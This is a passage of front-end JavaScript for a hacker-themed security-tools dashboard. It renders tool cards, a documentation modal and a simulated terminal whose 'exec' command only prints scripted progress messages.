                card.className = 'cmd-card';
                card.innerHTML = '<span class="cmd-name">' + c.name + '</span><span class="cmd-desc">' + c.desc + '</span>';
                cmdGrid.appendChild(card);
            });

            document.getElementById('modalOutput').textContent = doc.output;

            const useCases = document.getElementById('modalUseCases');
            useCases.innerHTML = '';
            doc.useCases.forEach(function(u) {
                const li = document.createElement('li');
                li.textContent = u;
                useCases.appendChild(li);
            });
        }

        const execBtn = document.getElementById('btnExecTool');
        const linkBtn = document.getElementById('btnLinkTool');

        if (tool && tool.exec) {
            execBtn.style.display = 'inline-block';
            linkBtn.style.display = 'none';
            execBtn.onclick = function() {
                closeToolModal();
                openTerminal();
                processCommand('exec ' + toolName);
            };
        } else {
            execBtn.style.display = 'none';
            linkBtn.style.display = 'inline-block';
            linkBtn.onclick = function() {
                window.open(tool ? tool.website : '#', '_blank');
            };
        }

        toolModal.classList.add('active');
    } catch (err) {
        console.error('openToolModal error:', err);
    }
}

function closeToolModal() {
    toolModal.classList.remove('active');
    currentToolDoc = null;
    currentToolInfo = null;
}

function findTool(name) {
    for (const category of Object.values(toolsData)) {
        const found = category.find(function(t) { return t.name === name; });
        if (found) return found;
    }
    return null;
}

// ============================================
// TERMINAL COMMAND INTERFACE
// ============================================

const terminalOverlay = document.createElement('div');
terminalOverlay.className = 'terminal-overlay';
terminalOverlay.innerHTML = '<div class="terminal-header"><div class="terminal-title">ROOT@CYBER:~#</div><button class="terminal-close" id="closeTerminal">✕</button></div><div class="terminal-body" id="terminalBody"><div class="terminal-line">Welcome to Cyber Tools Terminal v2.0</div><div class="terminal-line">Type \'help\' for available commands</div><div class="terminal-line"></div></div><div class="terminal-input"><span class="prompt">root@cyber:~$</span><input type="text" id="terminalInput" autofocus autocomplete="off"></div>';
document.body.appendChild(terminalOverlay);

let terminalHistory = ['help', 'ls', 'clear', 'exec', 'docs', 'news', 'matrix', 'exit'];
let terminalHistoryIndex = -1;

function openTerminal() {
    terminalOverlay.classList.add('active');
    const input = document.getElementById('terminalInput');
    if (input) input.focus();
}

function closeTerminal() {
    terminalOverlay.classList.remove('active');
}

function addTerminalLine(text, type) {
    type = type || 'normal';
    const body = document.getElementById('terminalBody');
    const line = document.createElement('div');
    line.className = 'terminal-line ' + type;
    line.textContent = text;
    body.appendChild(line);
    body.scrollTop = body.scrollHeight;
}

function processCommand(cmd) {
    try {
        const lower = cmd.trim().toLowerCase();
        const body = document.getElementById('terminalBody');

        if (lower === 'help') {
            addTerminalLine('Available commands:');
            addTerminalLine('  help      - Show this help menu');
            addTerminalLine('  ls        - List available tool categories');
            addTerminalLine('  exec <tool> - Execute a tool simulation');
            addTerminalLine('  docs <tool> - Open tool documentation');
            addTerminalLine('  news      - Refresh cyber intelligence feed');
            addTerminalLine('  matrix    - Toggle matrix rain intensity');
            addTerminalLine('  clear     - Clear terminal screen');
            addTerminalLine('  exit      - Close terminal');
        } else if (lower === 'ls') {
            addTerminalLine('recon/  scanning/  exploitation/  forensics/');
        } else if (lower.startsWith('exec ')) {
            const toolName = lower.substring(5).trim();
            executeToolSimulation(toolName);
        } else if (lower.startsWith('docs ')) {
            const toolName = lower.substring(5).trim();
            if (toolDocs[toolName]) {
                openToolModal(toolName);
                addTerminalLine('Opening documentation for ' + toolName + '...');
            } else {
                addTerminalLine('Documentation not available for: ' + toolName, 'error');
            }
        } else if (lower === 'news') {
            fetchCyberNews();
            addTerminalLine('News feed refreshed from Reddit (r/cybersecurity, r/netsec)');
        } else if (lower === 'matrix') {
            const canvas = document.querySelector('.matrix-canvas');
            if (canvas) {
                canvas.style.opacity = canvas.style.opacity === '0.15' ? '0.4' : '0.15';
            }
            addTerminalLine('Matrix intensity toggled');
        } else if (lower === 'clear') {
            body.innerHTML = '';
            addTerminalLine('Terminal cleared');
        } else if (lower === 'exit') {
            closeTerminal();
        } else {
            addTerminalLine('Command not found: ' + cmd, 'error');
        }
    } catch (err) {
        console.error('processCommand error:', err);
    }
}

function executeToolSimulation(toolName) {
    try {
        const body = document.getElementById('terminalBody');
        const tool = findTool(toolName);

        if (!tool) {
            addTerminalLine('Tool not found: ' + toolName, 'error');
            return;
        }

        addTerminalLine('[EXECUTING] ' + tool.name + '...', 'exec');
        addTerminalLine('> ' + tool.description, 'output');

        const steps = [
            '[*] Initializing module...',
            '[*] Loading signatures...',
            '[*] Scanning targets...',
            '[*] Analyzing results...',
            '[+] Execution complete'
        ];

        let stepIndex = 0;
        const interval = setInterval(function() {
            addTerminalLine(steps[stepIndex], 'output');
            stepIndex++;
            if (stepIndex >= steps.length) clearInterval(interval);
        }, 400);
    } catch (err) {
        console.error('executeToolSimulation error:', err);
    }
}

// ============================================
// TOOL RENDERING
// ============================================

function renderTools(category) {
    try {
        const gridId = category + 'Tools';
        const grid = document.getElementById(gridId);
        if (!grid) {
            console.error('Grid not found:', gridId);
            return;
        }
        grid.innerHTML = '';

        const tools = toolsData[category];
        if (!tools || tools.length === 0) {
            grid.innerHTML = '<div style="color:#666; padding:20px;">No tools in this category</div>';
            return;
        }

        tools.forEach(function(tool) {
            const card = document.createElement('div');
            card.className = 'tool-card';
            card.dataset.tool = tool.name;
            card.dataset.website = tool.website || '';
            card.dataset.exec = tool.exec ? 'true' : 'false';
            card.innerHTML = '<div class="tool-header"><h3>' + tool.name + '</h3><button class="exec-btn" data-tool="' + tool.name + '">EXEC</button></div><p>' + tool.description + '</p><span class="category">' + tool.category.trim() + '</span>';
            grid.appendChild(card);
        });

        grid.querySelectorAll('.exec-btn').forEach(function(btn) {
            btn.addEventListener('click', function(e) {
                e.stopPropagation();
                openTerminal();
                processCommand('exec ' + this.dataset.tool);
            });
        });

        grid.querySelectorAll('.tool-card').forEach(function(card) {
            card.addEventListener('click', function(e) {
                if (e.target.classList.contains('exec-btn')) return;
                openToolModal(this.dataset.tool);
            });
        });
    } catch (err) {
        console.error('renderTools error:', err);
    }
}

function renderDashboard() {
    try {
        const grid = document.getElementById('dashboardTools');
        if (!grid) {
            console.error('Dashboard tools grid not found');
            return;
        }
        grid.innerHTML = '';

        const allTools = [];
        Object.values(toolsData).forEach(function(arr) { allTools.push(...arr); });
        const featured = allTools.slice(0, 6);

        featured.forEach(function(tool) {
            const card = document.createElement('div');
            card.className = 'tool-card';
            card.dataset.tool = tool.name;
            card.dataset.website = tool.website || '';
            card.dataset.exec = tool.exec ? 'true' : 'false';
            card.innerHTML = '<div class="tool-header"><h3>' + tool.name + '</h3><button class="exec-btn" data-tool="' + tool.name + '">EXEC</button></div><p>' + tool.description + '</p><span class="category">' + tool.category.trim() + '</span>';
            grid.appendChild(card);
        });

        grid.querySelectorAll('.exec-btn').forEach(function(btn) {
            btn.addEventListener('click', function(e) {
                e.stopPropagation();
                openTerminal();
                processCommand('exec ' + this.dataset.tool);
            });
        });

        grid.querySelectorAll('.tool-card').forEach(function(card) {
            card.addEventListener('click', function(e) {
                if (e.target.classList.contains('exec-btn')) return;
                openToolModal(this.dataset.tool);
            });
        });
    } catch (err) {
        console.error('renderDashboard error:', err);
    }
}

function updateStats() {
    try {
        const totalTools = Object.values(toolsData).reduce(function(sum, arr) { return sum + arr.length; }, 0);
        const totalCategories = Object.keys(toolsData).length;
        const toolsEl = document.getElementById('totalTools');
        const catsEl = document.getElementById('totalCategories');
        const execsEl = document.getElementById('totalExecutions');
        if (toolsEl) toolsEl.textContent = totalTools;
        if (catsEl) catsEl.textContent = totalCategories;
        if (execsEl) execsEl.textContent = '0';
        console.log('Stats updated:', totalTools, 'tools,', totalCategories, 'categories');
    } catch (err) {
        console.error('updateStats error:', err);
    }
}

// ============================================
// UPTIME COUNTER
// ============================================

function startUptime() {
    try {
        const start = Date.now();
        setInterval(function() {
            const diff = Date.now() - start;
            const h = Math.floor(diff / 3600000).toString().padStart(2, '0');
            const m = Math.floor((diff % 3600000) / 60000).toString().padStart(2, '0');
            const s = Math.floor((diff % 60000) / 1000).toString().padStart(2, '0');
            const el = document.getElementById('uptime');
            if (el) el.textContent = h + ':' + m + ':' + s;
        }, 1000);
    } catch (err) {
        console.error('startUptime error:', err);
    }
}

// ============================================
// KEYBOARD SHORTCUTS
// ============================================

document.addEventListener('keydown', function(e) {
    try {
        if ((e.key === '`' || (e.ctrlKey && e.key === 'k')) && !e.shiftKey) {
            e.preventDefault();
            if (terminalOverlay.classList.contains('active')) {
                closeTerminal();
            } else {
                openTerminal();
            }
        }

        if (e.key === 'Escape' && toolModal.classList.contains('active')) {
            closeToolModal();
        }

        const input = document.getElementById('terminalInput');
        if (terminalOverlay.classList.contains('active') && document.activeElement === input) {
            if (e.key === 'Enter') {
                const cmd = input.value;
                addTerminalLine('root@cyber:~$ ' + cmd, 'command');
                processCommand(cmd);
                input.value = '';
                terminalHistoryIndex = -1;
            } else if (e.key === 'ArrowUp') {
                e.preventDefault();
                terminalHistoryIndex = Math.min(terminalHistoryIndex + 1, terminalHistory.length - 1);
                if (terminalHistoryIndex >= 0) input.value = terminalHistory[terminalHistoryIndex];
            } else if (e.key === 'ArrowDown') {
                e.preventDefault();
                terminalHistoryIndex = Math.max(terminalHistoryIndex - 1, -1);
                input.value = terminalHistoryIndex >= 0 ? terminalHistory[terminalHistoryIndex] : '';
            }
        }
    } catch (err) {
        console.error('Keydown error:', err);
    }
});

// ============================================
// NAVIGATION
// ============================================

document.addEventListener('DOMContentLoaded', function() {
    try {
        updateStats();
        renderDashboard();

        const navLinks = document.querySelectorAll('.nav-link');
        navLinks.forEach(function(link) {
            link.addEventListener('click', function(e) {
                e.preventDefault();
                navLinks.forEach(function(l) { l.classList.remove('active'); });
                link.classList.add('active');

                const section = link.dataset.section;
                document.querySelectorAll('section').forEach(function(s) { s.classList.remove('active'); });
                const sec = document.getElementById(section);
                if (sec) sec.classList.add('active');

                if (section !== 'dashboard' && section !== 'learning') {
                    renderTools(section);
                }
                if (section === 'learning') {
                    renderLearnTab('glossary');
                }
            });
        });

        const activeLink = document.querySelector('.nav-link.active');
        if (activeLink) activeLink.click();

        fetchCyberNews().catch(function() {});
        initMatrixRain();
        startUptime();

        const closeTerminalBtn = document.getElementById('closeTerminal');
        if (closeTerminalBtn) closeTerminalBtn.addEventListener('click', closeTerminal);

        const closeToolModalBtn = document.getElementById('closeToolModal');
        if (closeToolModalBtn) closeToolModalBtn.addEventListener('click', closeToolModal);

        const refreshBtn = document.getElementById('refreshBtn');
        if (refreshBtn) refreshBtn.addEventListener('click', fetchCyberNews);

        const newsPrevBtn = document.getElementById('newsPrev');
        if (newsPrevBtn) newsPrevBtn.addEventListener('click', function() {
            navigateNews('prev');
        });

        const newsNextBtn = document.getElementById('newsNext');
        if (newsNextBtn) newsNextBtn.addEventListener('click', function() {
            navigateNews('next');
        });

        document.querySelectorAll('.learn-tab').forEach(function(tab) {
            tab.addEventListener('click', function() {
                document.querySelectorAll('.learn-tab').forEach(function(t) { t.classList.remove('active'); });
                tab.classList.add('active');
                renderLearnTab(tab.dataset.learn);
            });
        });

        document.querySelectorAll('.install-tab').forEach(function(tab) {
            tab.addEventListener('click', function() {
                document.querySelectorAll('.install-tab').forEach(function(t) { t.classList.remove('active'); });
                document.querySelectorAll('.install-pane').forEach(function(p) { p.classList.remove('active'); });
                tab.classList.add('active');
                const pane = document.getElementById('install-' + tab.dataset.os);
                if (pane) pane.classList.add('active');
            });
        });

        toolModal.addEventListener('click', function(e) {
            if (e.target === toolModal) closeToolModal();
        });
    } catch (err) {
        console.error('App initialization error:', err);
        const toolsEl = document.getElementById('totalTools');
        const catsEl = document.getElementById('totalCategories');
        if (toolsEl) toolsEl.textContent = '20';
        if (catsEl) catsEl.textContent = '4';
    }
});

window.addEventListener('error', function(e) {
    console.error('Global JS error:', e.error);
});